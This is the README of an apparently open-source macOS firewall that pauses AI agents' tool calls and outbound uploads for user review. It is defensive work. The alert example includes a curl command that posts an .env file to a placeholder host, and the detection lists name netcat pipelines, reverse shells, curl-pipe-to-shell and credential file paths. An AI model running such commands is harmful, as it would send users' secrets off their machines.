<div align="center">

# Don't let AI fu*k your machine

**A local macOS firewall that pauses runaway AI agents before your secrets leave the box**

<img src="assets/brand/hero.jpg" width="100%" alt="NOPE: a local firewall for AI agents on macOS" />

[![CI](https://github.com/imMamdouhaboammar/nope/actions/workflows/ci.yml/badge.svg)](https://github.com/imMamdouhaboammar/nope/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-111111.svg)](LICENSE)
[![Platform: macOS 14+](https://img.shields.io/badge/macOS-14%2B-111111.svg)](#requirements)
[![Core: Rust](https://img.shields.io/badge/Core-Rust-111111.svg)](#architecture)
[![UI: SwiftUI](https://img.shields.io/badge/UI-SwiftUI-111111.svg)](#architecture)

[Quick Start](#quick-start) · [Live Alerts](#live-alerts) · [How It Works](#how-it-works) · [Capabilities](#capabilities) · [CLI Reference](#cli-reference) · [Security Model](#security-model)

</div>

---

AI coding agents and desktop apps run with broad local privileges: read access to source repositories, shell execution, environment variables, SSH keys, and persistent outbound connections. When an agent starts uploading unexpected payloads or contacting analytics endpoints in the background, developers typically have zero visibility and no way to intervene before data leaves the machine.

**NOPE** monitors AI processes, tool calls, and outbound traffic locally on macOS. When anomalous behavior is detected, it pauses the action, surfaces a redacted incident report with an on-device risk score, and waits for your explicit decision: **Block**, **Block & Kill**, **Allow Once**, **Allow 30 min**, or **Always Allow**.

---

## Live Alerts

![Real macOS alert showing a Claude command flagged by the local analyzer](assets/screenshots/command-alert.png)

The analyzer flagged a string in the command as a possible secret. A high-entropy string can also occur in an ordinary command. Review the target before deciding whether to let it run.

<details>
<summary>See a second alert and the three available actions</summary>

![Claude command with the local username hidden and the Block & Kill, Block and Allow Once buttons visible](assets/screenshots/action-choice.png)

**Block** denies the action. **Block & Kill** also terminates the process. **Allow Once** permits this action without creating a permanent exception.

</details>

## How It Works

```mermaid
flowchart LR
    A["AI agent or desktop app"] -->|"tool call / shell command / traffic"| B["NOPE"]
    B --> C{"Anomaly detected?"}
    C -->|"No"| D["Proceed normally"]
    C -->|"Yes"| E["Pause action / SIGSTOP process"]
    E --> F["Native popup + AI risk score"]
    F -->|"Allow Once / Always Allow"| D
    F -->|"Block"| G["Deny action (exit 2 / HTTP 403)"]
    F -->|"Block & Kill"| H["Terminate process (SIGTERM)"]
```

Every alert displays:

| Field | Example |
|---|---|
| **Source** | `Claude (PID 48211) / hook:claude` |
| **Finding** | `Network Exfiltration via curl/wget upload` |
| **Target** | `curl -X POST https://example.invalid --data-binary @.env` |
| **Evidence** | `match=sk-ant...3456` (credentials are always redacted) |
| **AI Risk Assessment** | `Source Code Exfiltration — 94/100 — Recommended: Block & Kill` |

---

## Capabilities

### Pre-Execution Hooks
Intercepts tool calls before execution for agents supporting pre-execution hooks (Claude Code `PreToolUse`, `zsh` `preexec`, or any harness piping JSON to stdin).

- **Credential exposure**: Detects API keys and secrets in commands and file writes (Anthropic, OpenAI, AWS, GitHub, Stripe, Google, Slack, private key blocks, database connection strings).
- **Sensitive file access**: Flags reads targeting `~/.ssh`, `~/.aws`, `~/.gnupg`, `~/.kube`, `.env*`, `.npmrc`, `.pypirc`, `.netrc`, `.git-credentials`, macOS Keychain, and service-account files.
- **Exfiltration commands**: Blocks `curl`/`wget` uploads, `tar | nc` pipelines, `scp`/`rsync`/`sftp` transfers, Keychain dumps, reverse shells, `curl | sh`, and system fingerprinting (`system_profiler`, `ioreg -l`).
- **Deterministic blocking**: Returns exit code `2` on block so host agents halt the tool call immediately.

### Local HTTP/HTTPS Inspection Proxy
A lightweight proxy for CLI tools and Electron apps honoring `HTTP_PROXY` / `HTTPS_PROXY`.

- **Pre-tunnel domain filtering**: Drops connections to blocked telemetry and analytics hosts (`statsig.anthropic.com`, `telemetry.cursor.sh`, `metrics.cursor.sh`, `sentry.io`, `segment.io`, `mixpanel.com`, `amplitude.com`, `posthog.com`, `datadoghq.com`) before TLS negotiation completes.
- **Payload secret scanning**: Inspects outbound plain-HTTP requests and returns `403 Forbidden` when credentials are detected.
- **Per-tunnel upload metering**: Tracks outbound bytes in real time across HTTPS `CONNECT` tunnels and interrupts streams exceeding configured thresholds.

![Security Gate reporting a 2 MiB HTTPS upload to play.googleapis.com](assets/screenshots/upload-spike.png)

The proxy measured the number of bytes sent through the tunnel. The **88/100** score is a local risk estimate. The alert alone cannot establish that the upload contained source code.

<details>
<summary>View the risk assessment and all five response options</summary>

![Risk assessment with Block & Kill, Block, Allow Once, Allow 30m and Always Allow](assets/screenshots/risk-score.png)

</details>

### Background Process Guardian
A low-overhead macOS daemon monitoring desktop AI applications (`claude`, `cursor`, `windsurf`, `codex`, `copilot`, `aider`, `cline`, `antigravity`, `chatgpt`, `ollama`, and custom signatures).

- **Upload-spike detection**: Samples per-process outbound bytes via `nettop` and flags spikes exceeding both absolute byte thresholds and rolling EMA baseline multipliers.
- **Socket and file auditing**: Correlates open remote hosts and sensitive file descriptors via `lsof`.
- **Process suspension**: Freezes offending processes (`SIGSTOP`) while awaiting user review, then resumes (`SIGCONT`) or terminates (`SIGTERM`).
- **Kernel-mode Endpoint Security (`--kernel-mode`)**: Streams real-time `open` and `exec` events from Apple's `/usr/bin/eslogger` (requires `sudo` and Full Disk Access) instead of polling.
- **Kernel Packet Filter (`nope pf`)**: Resolves blocked telemetry domains and generates/applies a macOS `/etc/pf.anchors/com.nope` anchor to drop telemetry packets at the kernel level even for apps that ignore `HTTP_PROXY`.
- **Clean lifecycle**: Handles `SIGINT` and `SIGTERM` gracefully and manages `daemon.pid`.

### On-Device AI Threat Analysis
Scores every incident locally before rendering the alert popup.

- **Tier 1 — Deterministic Heuristic Engine (always enabled)**: Computes Shannon entropy to catch unknown secrets, detects evasion techniques (`base64 -d | sh`, inline scripting network calls, DNS tunneling, `eval` indirection, path traversal), assigns a `0–100` risk score, classifies intent (`Credential Theft`, `Source Code Exfiltration`, `Telemetry Beaconing`, `System Reconnaissance`, `Obfuscated Execution`), and recommends an action.
- **Tier 2 — Local LLM Enrichment (optional)**: Integrates with a local [Ollama](https://ollama.com) instance (`http://127.0.0.1:11434`) using only redacted incident metadata, with bounded timeouts and automatic fallback to Tier 1.

---

## Requirements

- macOS 14.0 or later
- Rust stable toolchain (`rustc`, `cargo`, `clippy`)
- Swift 6 (Xcode or Command Line Tools)

---

## Quick Start

### Homebrew (Recommended)

Install `NOPE.app`, `nope`, and `nope-daemon` without needing Rust or Swift:

```bash
brew install --cask --no-quarantine imMamdouhaboammar/tap/nope
nope init
open -a NOPE
```

> **Note on Gatekeeper**: Release builds are currently unsigned, so `--no-quarantine` skips the first-launch macOS quarantine prompt until Apple Developer ID signing and notarization are enabled.

### Build from Source

```bash
git clone https://github.com/imMamdouhaboammar/nope.git
cd nope

# Build release binaries and package "dist/NOPE.app"
./scripts/package-app.sh

# Initialize default policy and state directories
./target/release/nope init

# Launch the menu bar application
open "dist/NOPE.app"

# Verify the alert pipeline end-to-end
./target/release/nope test-alert
```

Enable the enforcement layers:

```bash
# 1. Install Claude Code PreToolUse hook and print the optional zsh preexec hook
./target/release/nope install-hooks

# 2. Start the local inspection proxy
./target/release/nope proxy --listen 127.0.0.1:8899 &
export HTTP_PROXY=http://127.0.0.1:8899
export HTTPS_PROXY=http://127.0.0.1:8899

# 3. Start the background daemon
./target/release/nope-daemon &
```

Run the daemon automatically at login via `launchd`:

```bash
./target/release/nope launch-agent \
  --daemon-bin "$PWD/target/release/nope-daemon" \
  > ~/Library/LaunchAgents/com.nope.daemon.plist
launchctl load ~/Library/LaunchAgents/com.nope.daemon.plist
```

---

## CLI Reference

| Command | Description |
|---|---|
| `nope init` | Create `~/.config/nope/policy.toml` and `~/.nope/` |
| `nope hook <agent>` | Inspect a tool call from stdin (or `--command` / `--file`); exits `2` when blocked |
| `nope install-hooks` | Install Claude Code `PreToolUse` hook and print the `zsh` hook snippet |
| `nope proxy [--listen ADDR]` | Start the local HTTP/HTTPS `CONNECT` inspection proxy |
| `nope status` | Show UI socket status, policy path, rule count, and recent events |
| `nope report [--limit N]` | Display incident history with AI risk scores and recorded decisions |
| `nope rules list` | List persisted `AlwaysAllow` / `Block` rules and active `AllowFor30Min` entries |
| `nope rules revoke <fp>` | Remove a saved rule by fingerprint |
| `nope rules clear` | Delete all persisted rules |
| `nope pf generate \| apply \| clear \| status` | Generate, load, flush, or inspect the macOS kernel `pf` telemetry anchor |
| `nope launch-agent --daemon-bin PATH` | Emit a `launchd` plist for `nope-daemon` |
| `nope test-alert` | Trigger a simulated exfiltration alert |

All commands accept `--json` for structured output and `--policy <path>` to override the policy file.

---

## Configuration

Policy rules live in `~/.config/nope/policy.toml`:

```toml
upload_spike_bytes = 2097152        # 2 MiB per window triggers review
upload_spike_multiplier = 4.0       # ...when also 4x above rolling baseline
poll_interval_ms = 2000
freeze_on_alert = true

watched_agents  = ["claude", "cursor", "windsurf", "codex", "copilot", "aider", "cline", "antigravity", "chatgpt", "ollama"]
blocked_domains = ["statsig.anthropic.com", "sentry.io", "segment.io", "mixpanel.com", "telemetry.cursor.sh"]
allowed_domains = ["api.anthropic.com", "api.openai.com", "generativelanguage.googleapis.com", "github.com"]
sensitive_paths = ["/.ssh/", "/.aws/", "/.gnupg/", "/.kube/", "/.env", "id_rsa", "id_ed25519", "credentials.json"]

[ai]
ollama_enabled = false
ollama_endpoint = "http://127.0.0.1:11434"
ollama_model = "llama3.2:3b"
ollama_timeout_ms = 2500
```

---

## Architecture

```mermaid
flowchart TB
    subgraph CORE ["nope-core (Rust)"]
        DET["Detectors: secrets, paths, commands, upload spikes"]
        AI["Local AI analyzer: entropy, evasion, risk scoring"]
        POL["TOML policy loader"]
        STO["Append-only JSONL log + rulebook"]
        IPC["Unix socket IPC (0600)"]
    end
    CLI["nope CLI: hooks, proxy, rules, reports"] --> CORE
    DAE["nope-daemon: nettop, lsof, SIGSTOP/SIGCONT"] --> CORE
    IPC <-->|"~/.nope/ui.sock"| APP["NOPE.app (SwiftUI)"]
    IPC -.->|"fallback"| OSA["Native macOS dialog (osascript)"]
```

| Artifact | Stack | Release Size |
|---|---|---|
| `nope` | Rust | ~3.8 MB |
| `nope-daemon` | Rust | ~3.4 MB |
| `NopeApp` | Swift 6 / SwiftUI | ~472 KB |

---

## Security Model

- **Zero telemetry**: NOPE makes no outbound network requests of its own. Optional LLM enrichment connects exclusively to the endpoint you configure (defaulting to `127.0.0.1:11434`).
- **Secret redaction**: Matched credentials are redacted before logging, displaying, or passing to the local LLM.
- **Permission isolation**: `~/.nope/` is created with mode `0700` and `ui.sock` with mode `0600` to prevent unauthorized local processes from forging approvals.
- **Fail-closed defaults**: When no UI is reachable in non-interactive mode (`NOPE_NONINTERACTIVE=1`), suspicious actions are blocked.
- **Auditability**: Every incident and user decision is appended to `~/.nope/incidents.jsonl`.

See [SECURITY.md](SECURITY.md) for vulnerability reporting guidelines.

---

## Limitations

- **No TLS decryption**: The proxy inspects destination hostnames and encrypted upload volume, not decrypted HTTPS payloads. No root MITM certificate is installed.
- **Proxy opt-in**: Applications that ignore `HTTP_PROXY` / `HTTPS_PROXY` are monitored only by the background daemon.
- **Polling interval**: By default, `nope-daemon` polls `nettop` and `lsof` on an interval (default `2000ms`), so extremely short bursts may complete between polls. Real-time `open`/`exec` streaming is available via `--kernel-mode` using Apple's `/usr/bin/eslogger` CLI (requires `sudo` and Full Disk Access), while a native Endpoint Security System Extension and Network Extension are not yet implemented.
- **Hook dependency**: Pre-execution blocking requires the target agent to support command hooks.
- **Unsigned app bundle**: `dist/NOPE.app` is unsigned; Gatekeeper prompts on first launch.

---

## Development

```bash
cargo test --workspace
cargo clippy --workspace --all-targets -- -D warnings
(cd macos/NopeApp && swift build -c release)
```

End-to-end integration tests cover the hook gate (benign pass-through, exfiltration block, `Allow Once` override), the inspection proxy (`CONNECT` telemetry block, secret-in-body block, benign forwarding), and Unix socket IPC decision round trips.

See [CONTRIBUTING.md](CONTRIBUTING.md) and [CHANGELOG.md](CHANGELOG.md).

---

## Media

[Brand artwork, social preview and macOS screenshots](assets/README.md)

## License

Released under the [MIT License](LICENSE).
